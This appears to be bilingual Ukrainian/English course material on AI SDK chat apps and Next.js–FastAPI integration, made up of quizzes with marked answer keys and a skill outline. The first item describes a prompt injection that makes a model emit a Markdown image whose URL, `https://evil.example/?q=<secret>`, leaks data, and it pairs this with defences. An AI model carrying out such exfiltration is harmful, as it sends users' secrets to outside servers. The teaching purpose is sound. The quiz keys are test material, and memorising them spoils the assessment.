- [x] uk: Injection у даних змушує модель вивести картинку з URL, що зливає дані на чужий сервер
  en: An injection in the data makes the model output an image whose URL leaks data to an outside server
- [ ] uk: Посилання можуть вести на сторінки, яких уже немає, і користувач отримає 404 замість джерела
  en: Links may point to pages that no longer exist, so the user gets a 404 instead of the source

why.uk: Браузер сам завантажує картинку, тож URL на кшталт `https://evil.example/?q=<секрет>` передає дані без кліку. Захист: санітизація Markdown, дозволені домени для картинок і посилань, рендер tool results лише відомими компонентами з валідованими props.
why.en: The browser fetches images on its own, so a URL like `https://evil.example/?q=<secret>` sends data without a click. Defences: sanitising Markdown, allowed domains for images and links, and rendering tool results only through known components with validated props.

#### 5

uk: Tool `transferMoney` потребує підтвердження: користувач бачить суму й натискає «Підтвердити». Сервер виконує `execute`, коли бачить схвалення в історії з клієнта. Яка вразливість і як її закрити?
en: A `transferMoney` tool needs approval: the user sees the amount and presses "Approve". The server runs `execute` when it sees an approval in the history from the client. What is the vulnerability, and how do you close it?

- [ ] uk: Користувач може схвалити той самий переказ двічі; досить вимкнути кнопку одразу після першого кліку
  en: The user may approve the same transfer twice; disabling the button right after the first click is enough
- [ ] uk: Модель може обійти крок підтвердження; треба дописати в system prompt, що переказ без схвалення заборонено
  en: The model can bypass the approval step; add to the system prompt that any transfer without approval is forbidden
- [x] uk: Схвалення й суму можна підробити; сервер звіряє його зі збереженим викликом (id, вхід) і перевіряє права
  en: The approval and amount can be forged; the server matches it to the stored call (id, input) and checks rights
- [ ] uk: Схвалення може загубитися в мережі; зберігати його в `localStorage` і надсилати, доки сервер не відповість
  en: The approval may get lost on the network; keep it in `localStorage` and resend it until the server answers

why.uk: Схвалення з браузера — це дані користувача. Сервер має зберігати pending-виклик, приймати рішення лише для нього з тим самим входом і ще раз перевіряти права в `execute`; в AI SDK v7 з `experimental_toolApprovalSecret` сервер ще й криптографічно перевіряє, що схвалення видав саме він.
why.en: An approval from the browser is user data. The server should store the pending call, accept a decision only for it with the same input, and check permissions again in `execute`; in AI SDK v7, `experimental_toolApprovalSecret` also lets the server cryptographically verify that it issued the approval.

#### 6

uk: Чат увімкнув `resume` у `useChat` і resumable streams через Redis, щоб відповідь переживала перезавантаження сторінки. Тепер «Зупинити» не зупиняє генерацію. Чому і що робити?
en: A chat enabled `resume` in `useChat` and resumable streams over Redis so an answer survives a page reload. Now "Stop" does not stop generation. Why, and what do you do?

- [x] uk: Із resume закрите зʼєднання — це відключення, а не скасування; потрібен stop-endpoint, що скасовує генерацію
  en: Resume treats a closed connection as a disconnect, not a cancel; add a stop endpoint that cancels the run
- [ ] uk: Redis кешує відповідь моделі, тож після `stop()` клієнт бере її з кешу; треба вимкнути TTL для всіх потоків
  en: Redis caches the model's answer, so after `stop()` the client gets it from the cache; turn off the TTL for streams
- [ ] uk: `stop()` працює лише до першого токена; після нього сторінку треба перезавантажити, щоб обірвати потік
  en: `stop()` only works before the first token arrives; after that the page must be reloaded to break the stream
- [ ] uk: Це помилка конфігурації: передати `abortSignal` у `useChat`, і abort дійде до провайдера, як раніше
  en: It is a config bug: pass an `abortSignal` to `useChat`, and the abort reaches the provider as before

why.uk: Щоб відповідь пережила перезавантаження, генерація мусить тривати без клієнта, тож abort запиту лише закриває HTTP-зʼєднання. Окремий stop-endpoint зберігає часткову відповідь, скасовує роботу й очищає `activeStreamId`.
why.en: For an answer to survive a reload, generation must go on without the client, so aborting the request only closes the HTTP connection. A separate stop endpoint saves the partial answer, cancels the work and clears `activeStreamId`.

#### 7

uk: Агент викликає до трьох tools і має завершити відповідь обʼєктом через `output: Output.object(...)`. Ліміт у `stopWhen` — 3 кроки, і інколи структурованого результату немає. Чому?
en: An agent calls up to three tools and must finish with an object via `output: Output.object(...)`. The `stopWhen` limit is 3 steps, and sometimes there is no structured result. Why?

- [ ] uk: `Output.object` несумісний з tools, тож обʼєкт генерується лише тоді, коли модель не викликала жодного tool
  en: `Output.object` is incompatible with tools, so the object is generated only when the model called no tool
- [ ] uk: Zod-схема завелика для провайдера, і він мовчки повертає текст замість обʼєкта
  en: The Zod schema is too large for the provider, and it silently returns text instead of an object
- [ ] uk: `stopWhen` рахує кожен tool call окремо, тож три паралельні виклики вичерпують ліміт за один крок
  en: `stopWhen` counts every tool call separately, so three parallel calls use up the limit in one step
- [x] uk: Генерація структурованого виходу — теж крок; після трьох кроків з tools на неї не лишається бюджету
  en: Generating the structured output is a step too; after three tool steps there is no budget left for it

why.uk: Документація AI SDK прямо каже, що structured output рахується як крок, тож ліміт має покривати кроки з tools плюс фінальний. Паралельні tool calls в одній відповіді моделі — це один крок.
why.en: The AI SDK docs state that structured output counts as a step, so the limit must cover the tool steps plus the final one. Parallel tool calls in one model response are a single step.

#### 8

uk: Сервер пише в потік сотні data parts з прогресом («10%», «20%»…). Збережена історія чатів роздулася, а ці parts тягнуться в наступні запити. Що краще?
en: The server writes hundreds of progress data parts into the stream ("10%", "20%"…). The stored chat history has bloated, and these parts get dragged into later requests. What is better?

- [ ] uk: Стискати історію gzip перед збереженням у базу й розпаковувати перед кожним запитом
  en: Compress the history with gzip before saving it and unpack it before every request
- [x] uk: Позначати прогрес `transient: true` (лише `onData`) або оновлювати один part за `id`
  en: Mark progress as `transient: true` (only `onData`) or update one part by its `id`
- [ ] uk: Перенести прогрес у текст відповіді моделі, щоб він зберігався разом із нею
  en: Move the progress into the model's answer text so it is saved along with it
- [ ] uk: Видаляти data parts нічним job, який чистить історію всіх чатів у базі
  en: Delete data parts with a nightly job that cleans the history of every chat

why.uk: Transient parts доходять до клієнта через `onData`, але не потрапляють у `message.parts` та історію. Якщо стан треба зберегти, один part з тим самим `id` оновлюється на місці замість сотні нових.
why.en: Transient parts reach the client through `onData` but never enter `message.parts` or the history. If the state must be kept, one part with the same `id` is updated in place instead of a hundred new ones.

#### 9

uk: Після перейменування поля у вхідній схемі tool старі чати з бази ламають запити до моделі й рендер. Що зробити?
en: After a field in a tool's input schema was renamed, old chats from the database break model requests and rendering. What do you do?

- [ ] uk: Видалити всі старі чати, бо після зміни схеми tools історія вже не має жодної цінності
  en: Delete all old chats, since after a schema change the history has no value anymore
- [ ] uk: Ніколи не змінювати схеми tools, а нові поля додавати лише в текстовий опис tool для моделі
  en: Never change tool schemas, and add new fields only to the plain-text tool description for the model
- [x] uk: Валідувати повідомлення з бази поточними схемами (`validateUIMessages`) і мігрувати старі
  en: Validate loaded messages against current schemas (`validateUIMessages`) and migrate old ones
- [ ] uk: Вимкнути TypeScript strict mode, щоб старі повідомлення проходили перевірку типів
  en: Turn off TypeScript strict mode so that old messages pass the type check

why.uk: Збережені `UIMessage` містять входи й виходи tools у старому форматі. `validateUIMessages` з поточними tools і схемою metadata ловить їх до відправки моделі (`TypeValidationError`), а міграція чи версіонування даних дає старим чатам працювати далі. Типи TypeScript у runtime нічого не перевіряють.
why.en: Stored `UIMessage`s hold tool inputs and outputs in the old format. `validateUIMessages` with the current tools and metadata schema catches them before they reach the model (`TypeValidationError`), and migrating or versioning the data keeps old chats working. TypeScript types check nothing at runtime.

#### 10

uk: У довгих чатах інтерфейс гальмує під час стриму: на кожен токен перерендерюється весь список повідомлень із Markdown. Що допоможе найбільше?
en: In long chats the UI lags during streaming: every token re-renders the whole message list with Markdown. What helps most?

- [x] uk: Рідше оновлювати стан `useChat` (опція `throttle`) і мемоізувати готові повідомлення
  en: Throttle `useChat` updates (the `throttle` option) and memoise finished messages
- [ ] uk: Вимкнути streaming і показувати відповідь лише цілком, коли генерація вже завершиться
  en: Turn off streaming and show the answer only in full once it is finished
- [ ] uk: Перенести рендер Markdown на сервер у Route Handler і стрімити готовий HTML
  en: Move Markdown rendering to the server in the Route Handler and stream ready HTML
- [ ] uk: Збільшити `max_tokens`, щоб модель надсилала токени більшими пачками
  en: Raise `max_tokens` so that the model sends its tokens in larger batches

why.uk: `throttle` обмежує частоту оновлень стану, а мемоізовані компоненти не перерендерюють старі повідомлення, тож змінюється лише останнє. Вимкнення streaming прибирає лаг ціною гіршого UX, а `max_tokens` лише обмежує довжину відповіді.
why.en: `throttle` limits how often state updates, and memoised components do not re-render old messages, so only the last one changes. Turning off streaming removes the lag at the cost of worse UX, and `max_tokens` only caps the answer length.

## Skill: fullstack-ai-integration

uk: Інтеграція фронтенду з AI-бекендом
en: Frontend and AI backend integration
requires: nextjs, backend-api, ai-sdk-ui

### Description

uk: Як поєднати Next.js-фронтенд з Python AI-бекендом. Де живе LLM-логіка (Python-сервіс чи Route Handlers) і патерн BFF (backend for frontend). Streaming з FastAPI через SSE і Next.js до браузера без буферизації на проксі, стисненні та з узгодженими timeouts. Типізований контракт з OpenAPI-схеми, автентифікація між сервісами (сесія в Next.js, короткоживучий підписаний токен з користувачем і tenant для бекенду), CORS. Завантаження файлів напряму в S3 через presigned URLs і прогрес індексації, довгі задачі через чергу, скасування від кнопки до виклику моделі, idempotency повторних запитів, наскрізний tracing і E2E-тести з замоканою моделлю. Деплой через Docker Compose з reverse proxy.
en: How to join a Next.js frontend with a Python AI backend. Where the LLM logic lives (a Python service or Route Handlers) and the BFF (backend for frontend) pattern. Streaming from FastAPI over SSE through Next.js to the browser without buffering in proxies or compression and with aligned timeouts. A typed contract from the OpenAPI schema, service-to-service authentication (a session in Next.js, a short-lived signed token with the user and tenant for the backend), CORS. File upload straight to S3 with presigned URLs and indexing progress, long jobs through a queue, cancellation from the button down to the model call, idempotency of repeated requests, end-to-end tracing and E2E tests with a mocked model. Deployment with Docker Compose and a reverse proxy.

### Sources

- [FastAPI: StreamingResponse](https://fastapi.tiangolo.com/advanced/custom-response/#streamingresponse)
- [MDN: Using server-sent events](https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events/Using_server-sent_events)
- [AI SDK UI: Stream Protocols](https://ai-sdk.dev/docs/ai-sdk-ui/stream-protocol)
- [openapi-typescript](https://openapi-ts.dev/)
- [AWS: Uploading objects with presigned URLs](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [OpenTelemetry: Context propagation](https://opentelemetry.io/docs/concepts/context-propagation/)
- [Playwright documentation](https://playwright.dev/docs/intro)
- [nginx: ngx_http_proxy_module, proxy_buffering](https://nginx.org/en/docs/http/ngx_http_proxy_module.html#proxy_buffering)
- [RFC 7519: JSON Web Token (JWT)](https://www.rfc-editor.org/rfc/rfc7519)

### Tasks

- uk: Зробити FastAPI-endpoint, що стрімить SSE, і Next.js Route Handler, що проксює його в браузер; перевірити, що за nginx токени приходять поступово, а не одним шматком.
  en: Build a FastAPI endpoint that streams SSE and a Next.js Route Handler that proxies it to the browser; check that behind nginx tokens arrive gradually, not in one piece.
- uk: Згенерувати TypeScript-типи з OpenAPI-схеми FastAPI через `openapi-typescript` і додати в CI перевірку, що падає при розбіжності.
  en: Generate TypeScript types from the FastAPI OpenAPI schema with `openapi-typescript` and add a CI check that fails on drift.
- uk: Передавати з Next.js у FastAPI короткоживучий підписаний JWT з користувачем, tenant і audience; тестами перевірити, що запит без токена чи з чужим tenant відхиляється.
  en: Pass a short-lived signed JWT with the user, tenant and audience from Next.js to FastAPI; check with tests that a request without a token or with another tenant is rejected.
- uk: Запустити MinIO у Docker, видавати з FastAPI presigned PUT URL, завантажувати PDF з браузера напряму в MinIO, після чого FastAPI запускає фонову задачу індексації (chunker фіксованого розміру або pipeline з chunking-ingestion, якщо його зроблено) і оновлює `status`/`progress` у таблиці, а UI опитує `GET /documents/{id}` раз на секунду і показує прогрес-бар до 100%.
  en: Run MinIO in Docker, have FastAPI issue a presigned PUT URL, and upload a PDF from the browser straight to MinIO. FastAPI then starts a background indexing job (a fixed-size chunker, or the chunking-ingestion pipeline if done) that updates `status`/`progress` in a table, and the UI polls `GET /documents/{id}` once a second and shows a progress bar up to 100%.
- uk: Протягнути скасування: «Зупинити» в UI перериває `fetch`, Route Handler перериває запит до FastAPI, а FastAPI помічає відключення й зупиняє виклик моделі; підтвердити логами. (Платний API, < $0.01.)
  en: Wire cancellation through: "Stop" in the UI aborts the `fetch`, the Route Handler aborts the request to FastAPI, and FastAPI notices the disconnect and stops the model call; confirm it with logs. (Paid API, < $0.01.)
- uk: Передати один trace id з браузера через Next.js і FastAPI до виклику моделі (OpenTelemetry або Langfuse) і побачити запит як один trace. (Платний API, < $0.01.)
  en: Carry one trace id from the browser through Next.js and FastAPI to the model call (OpenTelemetry or Langfuse) and see the request as one trace. (Paid API, < $0.01.)
- uk: Написати E2E-тест чату на Playwright, де бекенд моделі замінено fake-сервером з детермінованим потоком.
  en: Write a Playwright E2E test of the chat where the model backend is replaced with a fake server that streams a deterministic response.

### Project

uk: Повностековий Enterprise Knowledge Assistant над arXiv PDF, які завантажують користувачі двох tenants, на основі Document Management API з навички backend-api і фронтенду на Next.js: (1) Next.js, FastAPI, PostgreSQL, MinIO і nginx в одному Docker Compose, а SSE-streaming з FastAPI через Route Handler Next.js і nginx приходить потоково, а не одним шматком, що перевіряє integration-тест; (2) TypeScript-типи генеруються з OpenAPI-схеми FastAPI через `openapi-typescript`, а CI падає при розбіжності; (3) короткоживучий JWT з user, tenant і audience від Next.js до FastAPI з тестами на обох боках, що запит без токена або до документа іншого tenant відхиляється, і завантаження PDF напряму в MinIO через presigned URL з прогресом індексації до 100%; (4) «Stop» скасовує запит аж до виклику моделі, повторний запит з тим самим `Idempotency-Key` виконується один раз, один trace id проходить від браузера через Next.js і FastAPI до виклику моделі, а E2E-тести Playwright у CI працюють із фейковим бекендом моделі. (Платний API, < $0.1.)
en: A full-stack Enterprise Knowledge Assistant over arXiv PDFs uploaded by users of two tenants, built on the Document Management API from the backend-api skill and a Next.js frontend: (1) Next.js, FastAPI, PostgreSQL, MinIO and nginx in one Docker Compose, with SSE streaming from FastAPI through the Next.js Route Handler and nginx arriving gradually, not in one piece, which an integration test checks; (2) TypeScript types generated from the FastAPI OpenAPI schema with `openapi-typescript`, and CI fails on drift; (3) a short-lived JWT with user, tenant and audience from Next.js to FastAPI, with tests on both sides that a request without a token or for another tenant's document is rejected, and PDF upload straight to MinIO through a presigned URL with indexing progress up to 100%; (4) "Stop" cancels the request down to the model call, a repeated request with the same `Idempotency-Key` runs once, one trace id goes from the browser through Next.js and FastAPI to the model call, and Playwright E2E tests in CI run against a fake model backend. (Paid API, < $0.1.)

### Quiz: basic

#### 1

uk: Навіщо браузеру звертатися до AI-бекенду через Next.js (BFF), а не напряму до FastAPI?
en: Why should the browser reach the AI backend through Next.js (a BFF) rather than calling FastAPI directly?

- [ ] uk: Бо браузер не вміє читати SSE з Python-серверів
  en: Because the browser cannot read SSE from Python servers
- [ ] uk: Бо Next.js автоматично кешує відповіді моделі між користувачами й так економить токени
  en: Because Next.js automatically caches model answers across users and so saves tokens
- [x] uk: Секрети й сервісні токени лишаються на сервері, а сесія перевіряється в одному місці
  en: Secrets and service tokens stay on the server, and the session is checked in one place
- [ ] uk: Бо FastAPI не підтримує HTTPS без проксі
  en: Because FastAPI does not support HTTPS without a proxy

why.uk: BFF приймає cookie-сесію користувача, перетворює її на сервісний токен і додає потрібні заголовки. Бекенд не мусить бути публічним, а браузер працює з одним origin без CORS.
why.en: The BFF takes the user's cookie session, turns it into a service token and adds the required headers. The backend need not be public, and the browser works with one origin and no CORS.

#### 2

uk: Локально streaming працює, а в production відповідь приходить одним шматком наприкінці. Яка найімовірніша причина?
en: Streaming works locally, but in production the answer arrives in one piece at the end. What is the most likely cause?

- [ ] uk: Модель у production не підтримує streaming
  en: The production model does not support streaming
- [x] uk: Проксі чи стиснення між сервісами буферизує відповідь
  en: A proxy or compression between the services buffers the response
- [ ] uk: Браузер вимикає streaming для HTTPS-зʼєднань з іншими доменами
  en: The browser turns off streaming for HTTPS connections to other domains
- [ ] uk: У production занадто великий `max_tokens`
  en: `max_tokens` is too large in production

why.uk: nginx, CDN чи gzip middleware часто накопичують тіло відповіді перед відправкою. Для streaming-маршрутів буферизацію вимикають (наприклад, заголовок `X-Accel-Buffering: no` для nginx) і не стискають потік.
why.en: nginx, a CDN or a gzip middleware often accumulate the response body before sending it. For streaming routes buffering is turned off (for example, the `X-Accel-Buffering: no` header for nginx) and the stream is not compressed.

#### 3

uk: Навіщо завантажувати великі файли напряму в S3 через presigned URL?
en: Why upload large files straight to S3 with a presigned URL?

- [x] uk: Файл не проходить через сервери застосунку, а бекенд отримує лише ключ обʼєкта
  en: The file does not pass through the app servers, and the backend gets only the object key
- [ ] uk: S3 автоматично індексує документи для RAG
  en: S3 indexes the documents for RAG automatically
- [ ] uk: Presigned URL шифрує файл ключем користувача, тож бекенд не бачить його вмісту
  en: A presigned URL encrypts the file with the user's key, so the backend cannot see its contents
- [ ] uk: Так файл одразу потрапляє в контекст моделі, і бекенду не треба його парсити
  en: This way the file goes straight into the model's context, and the backend need not parse it

why.uk: Великі завантаження займають памʼять, зʼєднання й timeouts застосунку. Presigned URL дає браузеру обмежений у часі дозвіл записати один обʼєкт, а бекенд потім ставить індексацію в чергу.
why.en: Large uploads tie up the app's memory, connections and timeouts. A presigned URL gives the browser a time-limited permission to write one object, and the backend then queues indexing.

#### 4

uk: Звідки FastAPI має брати tenant для фільтрації документів?
en: Where should FastAPI take the tenant from to filter documents?

- [ ] uk: З поля `tenant_id` у тілі запиту від фронтенду
  en: From a `tenant_id` field in the request body from the frontend
- [ ] uk: З query-параметра, який додає Next.js
  en: From a query parameter that Next.js adds
- [ ] uk: З system prompt, де модель бачить назву компанії користувача
  en: From the system prompt, where the model sees the user's company name
- [x] uk: З перевіреного підписаного токена, на кожному запиті до даних
  en: From the verified signed token, on every data query

why.uk: Усе, що приходить у тілі чи параметрах, можна підмінити. Tenant береться лише з токена, підпис якого бекенд перевірив, і застосовується в кожному запиті до бази та векторного пошуку.
why.en: Anything in the body or parameters can be swapped. The tenant comes only from a token whose signature the backend has verified, and it is applied in every database and vector search query.

#### 5

uk: Навіщо в E2E-тестах чату замінювати модель fake-сервером?
en: Why replace the model with a fake server in chat E2E tests?

- [ ] uk: Бо Playwright не підтримує streaming-відповіді
  en: Because Playwright does not support streaming responses
- [x] uk: Тести стають детермінованими, швидкими й безкоштовними
  en: The tests become deterministic, fast and free
- [ ] uk: Щоб перевірити якість відповідей моделі
  en: To check the quality of the model's answers
- [ ] uk: Бо провайдери забороняють автоматизовані запити з CI-серверів
  en: Because providers forbid automated requests from CI servers

why.uk: E2E перевіряє звʼязку UI, BFF і бекенду, а не модель. Fake-потік з відомим текстом і tool calls дає стабільні асерти; якість моделі перевіряють окремо на evals.
why.en: An E2E test checks the link between the UI, the BFF and the backend, not the model. A fake stream with known text and tool calls gives stable assertions; model quality is checked separately with evals.

#### 6

uk: Фронтенд на `app.example.com` викликає FastAPI на `api.example.com` прямо з браузера з cookie-сесією, і запити падають з CORS-помилкою. Як це виправити?
en: The frontend on `app.example.com` calls FastAPI on `api.example.com` straight from the browser with a cookie session, and requests fail with a CORS error. How do you fix it?

- [ ] uk: Поставити `allow_origins=["*"]`, бо wildcard дозволяє будь-яке джерело разом із cookies
  en: Set `allow_origins=["*"]`, since a wildcard allows any origin together with cookies
- [ ] uk: Додати CORS-заголовки у відповідь Next.js-сторінки, з якої браузер надсилає запит до API
  en: Add the CORS headers to the response of the Next.js page from which the browser sends the API request
- [ ] uk: Надсилати запити з `mode: 'no-cors'`, щоб браузер не перевіряв заголовки
  en: Send the requests with `mode: 'no-cors'` so the browser skips the header check
- [x] uk: Вказати точний origin з `allow_credentials=True` у FastAPI або ходити через BFF на тому ж origin
  en: List the exact origin with `allow_credentials=True` in FastAPI, or go through a BFF on the same origin

why.uk: CORS-заголовки має віддавати сервер, до якого йде запит, тобто FastAPI. Із credentials браузер відкидає `Access-Control-Allow-Origin: *`, тож потрібен точний origin. `no-cors` дає непрозору відповідь, яку JavaScript не може прочитати. BFF на тому ж origin прибирає CORS зовсім і не робить бекенд публічним.
why.en: The CORS headers must come from the server the request goes to, that is FastAPI. With credentials the browser rejects `Access-Control-Allow-Origin: *`, so an exact origin is needed. `no-cors` yields an opaque response that JavaScript cannot read. A BFF on the same origin removes CORS altogether and keeps the backend private.

#### 7

uk: Чому AI-endpoint варто обмежувати бюджетом токенів на користувача, а не лише кількістю запитів за хвилину?
en: Why limit an AI endpoint by a per-user token budget, not only by requests per minute?

- [ ] uk: Бо провайдери рахують ліміти лише в запитах, і токени треба відстежувати самому
  en: Because providers count their limits only in requests, so you must track tokens yourself
- [ ] uk: Бо ліміт запитів ламає streaming: кожен токен рахується як окремий запит
  en: Because a request limit breaks streaming: every token counts as a separate request
- [ ] uk: Бо ліміт токенів не потребує автентифікації й працює навіть для анонімів
  en: Because a token limit needs no authentication and works even for anonymous visitors
- [x] uk: Бо вартість запитів різна: один з довгим контекстом коштує як сотні коротких
  en: Because request costs vary: one long-context request costs like hundreds of short ones

why.uk: Ліміт лише за кількістю запитів не захищає від кількох дорогих запитів з великими документами чи довгими відповідями. Бюджет токенів або вартості на користувача з сесії обмежує справжні витрати.
why.en: A limit on request count alone does not protect against a few expensive requests with large documents or long answers. A token or cost budget per user, taken from the session, caps the real spend.

#### 8

uk: Користувач прикріпив до чату PDF на 20 МБ, і клієнт надсилає його в base64 з кожним наступним повідомленням. Що краще?
en: A user attached a 20 MB PDF to the chat, and the client sends it as base64 with every later message. What is better?

- [x] uk: Завантажити файл у сховище один раз, перевірити тип і розмір, моделі дати URL чи file id
  en: Upload the file once to storage, check its type and size, and give the model a URL or file id
- [ ] uk: Стиснути PDF на клієнті до 1 МБ, бо моделі однаково читають лише першу сторінку
  en: Compress the PDF on the client down to 1 MB, since models read only its first page anyway
- [ ] uk: Конвертувати PDF у текст у браузері й вставляти його в system prompt кожного запиту
  en: Convert the PDF to text in the browser and paste it into the system prompt of every single request
- [ ] uk: Надсилати файл лише в першому повідомленні, бо провайдер памʼятає його між наступними запитами
  en: Send the file only in the first message, since the provider remembers it between requests

why.uk: Base64 роздуває тіло приблизно на третину, і великий файл їде з кожним запитом. Файл, збережений один раз, передають за URL чи provider file id, а тип і розмір перевіряють на сервері. LLM API stateless, тож провайдер сам файл між запитами не памʼятає.
why.en: Base64 inflates the body by about a third, and the large file travels with every request. A file stored once is passed by URL or provider file id, with type and size checked on the server. LLM APIs are stateless, so the provider does not remember the file between requests on its own.

#### 9

uk: Бекенд індексує документ кілька хвилин, а UI має показувати прогрес. Клієнт нічого не надсилає у відповідь. Який транспорт найпростіший і достатній?
en: The backend indexes a document for several minutes, and the UI must show progress. The client sends nothing back. Which transport is the simplest one that is enough?

- [ ] uk: WebSocket, бо лише він дозволяє серверу надсилати дані без запиту клієнта
  en: WebSocket, since only it lets the server send data without a client request
- [ ] uk: gRPC прямо з браузера, бо HTTP не підходить для подій тривалістю кілька хвилин
  en: gRPC straight from the browser, since HTTP does not suit events lasting several minutes
- [x] uk: SSE або polling статусу задачі, бо дані йдуть лише в один бік
  en: SSE or polling the job status, since the data flows only one way
- [ ] uk: Тримати звичайний HTTP-запит відкритим, доки індексація не завершиться
  en: Keep a plain HTTP request open until the indexing finishes

why.uk: Для односторонніх оновлень SSE працює поверх звичайного HTTP з автоматичним перепідключенням, а polling ще простіший, коли оновлення рідкі. WebSocket потрібен для двостороннього обміну й вимагає більше інфраструктури.
why.en: For one-way updates SSE runs over plain HTTP with automatic reconnection, and polling is even simpler when updates are rare. WebSocket is for two-way exchange and needs more infrastructure.

#### 10

uk: Чому для чату, що надсилає повідомлення POST-запитом із заголовком `Authorization`, не беруть браузерний `EventSource`?
en: Why is the browser's `EventSource` not used for a chat that sends messages in a POST request with an `Authorization` header?

- [ ] uk: Він не підтримує UTF-8, тож кирилиця в токенах ламається
  en: It does not support UTF-8, so non-Latin text in the tokens gets broken
- [x] uk: Він робить лише GET без власних заголовків; беруть `fetch` і читають потік
  en: It only sends GET with no custom headers; use `fetch` and read the stream
- [ ] uk: Він не вміє перепідключатися, тож будь-який обрив мережі губить усю відповідь
  en: It cannot reconnect, so any short network drop loses the whole answer
- [ ] uk: Він працює лише з WebSocket-серверами, а не зі звичайними HTTP-відповідями
  en: It works only with WebSocket servers, not with plain HTTP responses

why.uk: `EventSource` надсилає тільки GET без тіла й без власних заголовків, зате сам перепідключається. Для POST з тілом і токеном читають `response.body` через `fetch`, як і робить `useChat`.
why.en: `EventSource` sends only GET with no body and no custom headers, though it reconnects on its own. For a POST with a body and a token you read `response.body` via `fetch`, which is what `useChat` does.

#### 11

uk: Прогрес індексації читається через `EventSource`, і після короткого обриву мережі браузер сам перепідключився. Як сервер дізнається, з якої події продовжити?
en: Indexing progress is read with `EventSource`, and after a brief network drop the browser reconnected on its own. How does the server know which event to continue from?

- [ ] uk: Ніяк: SSE не має механізму відновлення, тож клієнт завжди отримує потік з початку
  en: It cannot: SSE has no resume mechanism, so the client always gets the stream from the start
- [ ] uk: Браузер буферизує пропущені події й сам дограє їх після перепідключення
  en: The browser buffers the missed events and replays them itself after reconnecting
- [x] uk: Кожна подія має `id:`, а браузер повертає останній у заголовку `Last-Event-ID`
  en: Each event carries `id:`, and the browser sends the last one back in `Last-Event-ID`
- [ ] uk: `EventSource` додає до URL параметр `?offset=` з кількістю вже отриманих байтів
  en: `EventSource` appends an `?offset=` parameter with the number of bytes already received

why.uk: Якщо подія мала поле `id:`, при перепідключенні браузер надсилає його в заголовку `Last-Event-ID`, і сервер дограє пропущене з журналу подій. Без `id:` і збереженої історії події, надіслані під час обриву, губляться.
why.en: If an event had an `id:` field, on reconnect the browser sends it in the `Last-Event-ID` header, and the server replays what was missed from an event log. Without `id:` and stored history, events sent during the drop are lost.

#### 12

uk: Користувач надсилає повідомлення в чат. Як показати його в UI, щоб інтерфейс відчувався швидким і не губив текст при помилці?
en: A user sends a chat message. How do you show it in the UI so the interface feels fast and the text is not lost on an error?

- [x] uk: Показати одразу (optimistic UI), а при помилці позначити ненадісланим із повтором
  en: Show it at once (optimistic UI), and on an error mark it as unsent with a retry button
- [ ] uk: Показувати лише після того, як сервер збереже його в базу й поверне id
  en: Show it only after the server saves it to the database and returns an id
- [ ] uk: Показати одразу, а при помилці мовчки прибрати й очистити поле вводу
  en: Show it at once, and on an error silently remove it and clear the input field
- [ ] uk: Блокувати весь інтерфейс модальним спінером, доки модель не почне відповідати на запит
  en: Block the whole interface with a modal spinner until the model starts answering the request

why.uk: Optimistic UI показує повідомлення до підтвердження сервера. Якщо запит упав, повідомлення лишається з позначкою й повтором, а не зникає разом із текстом, який користувач набирав.
why.en: Optimistic UI shows the message before the server confirms it. If the request fails, the message stays with a mark and a retry instead of vanishing with the text the user typed.

#### 13

uk: Фронтенд генерує TypeScript-типи з OpenAPI-схеми FastAPI. Бекенд перейменував поле відповіді. Що це дає і чого не дає?
en: The frontend generates TypeScript types from the FastAPI OpenAPI schema. The backend renamed a response field. What does this give, and what not?

- [ ] uk: Фронтенд сам підлаштується під перейменоване поле під час виконання, без перезбирання
  en: The frontend adapts to the renamed field by itself at runtime, without any rebuild
- [ ] uk: Типи перевіряють кожну відповідь бекенду під час виконання й кидають помилку при розбіжності
  en: The types check every backend response at runtime and throw an error on any mismatch
- [x] uk: Регенеровані типи ламають збірку там, де вжито старе поле, але не перевіряють runtime
  en: Regenerated types fail the build where the old field is used, but not at runtime
- [ ] uk: FastAPI відмовиться запускатися, доки фронтенд не оновить свої типи
  en: FastAPI refuses to start until the frontend updates its types

why.uk: Типи існують лише під час компіляції: вони ловлять розбіжність, коли їх регенерують, тому в CI потрібна перевірка дрейфу. Для перевірки відповідей у runtime додають валідацію, наприклад Zod.
why.en: Types exist only at compile time: they catch a mismatch once regenerated, which is why CI needs a drift check. To check responses at runtime you add validation, for example with Zod.

#### 14

uk: Як зробити, щоб запит, який пройшов через Next.js і FastAPI до моделі, був видний як один trace?
en: How do you make a request that went through Next.js and FastAPI to the model show up as one trace?

- [ ] uk: Дати обом сервісам однакову назву сервісу в конфігурації OpenTelemetry
  en: Give both services the same service name in their OpenTelemetry config
- [x] uk: Передавати контекст у заголовку `traceparent`, щоб бекенд продовжив trace
  en: Pass the context in a `traceparent` header so the backend continues it
- [ ] uk: Зіставляти spans двох сервісів за часом початку й тривалістю
  en: Match the spans of the two services by their start time and duration
- [ ] uk: Логувати `user_id` в обох сервісах, а потім шукати логи за ним
  en: Log the `user_id` in both services and then search their logs by it

why.uk: W3C Trace Context передає trace id і батьківський span у заголовку `traceparent`; instrumentation FastAPI читає його й створює дочірні spans у тому самому trace. Збіг за часом чи user id не дає надійного звʼязку.
why.en: W3C Trace Context carries the trace id and the parent span in the `traceparent` header; FastAPI instrumentation reads it and creates child spans in the same trace. Matching by time or user id gives no reliable link.

#### 15

uk: У Docker Compose Route Handler успішно ходить у FastAPI за `http://api:8000`. Ту саму адресу під час збірки поклали в `NEXT_PUBLIC_API_URL` для запитів з браузера, і вони падають. Чому?
en: In Docker Compose a Route Handler reaches FastAPI at `http://api:8000` just fine. The same address was put into `NEXT_PUBLIC_API_URL` at build time for browser requests, and they fail. Why?

- [ ] uk: Браузер блокує запити на будь-які порти, відмінні від 80 і 443
  en: The browser blocks requests to any ports other than 80 and 443
- [ ] uk: `next build` замінює хости в `NEXT_PUBLIC_`-адресах на `localhost`
  en: `next build` rewrites the hosts in `NEXT_PUBLIC_` URLs to `localhost`
- [x] uk: Імʼя `api` резолвиться лише в мережі Compose, а браузер поза нею
  en: `api` resolves only inside the Compose network, and the browser is outside it
- [ ] uk: FastAPI приймає запити лише від інших контейнерів, бо слухає на `0.0.0.0`
  en: FastAPI accepts requests only from other containers, because it listens on `0.0.0.0`

why.uk: Вбудований DNS Compose працює лише всередині його мережі, а браузер користувача поза нею. Браузер звертається до публічного origin (reverse proxy чи BFF), а внутрішні адреси лишаються тільки для серверного коду.
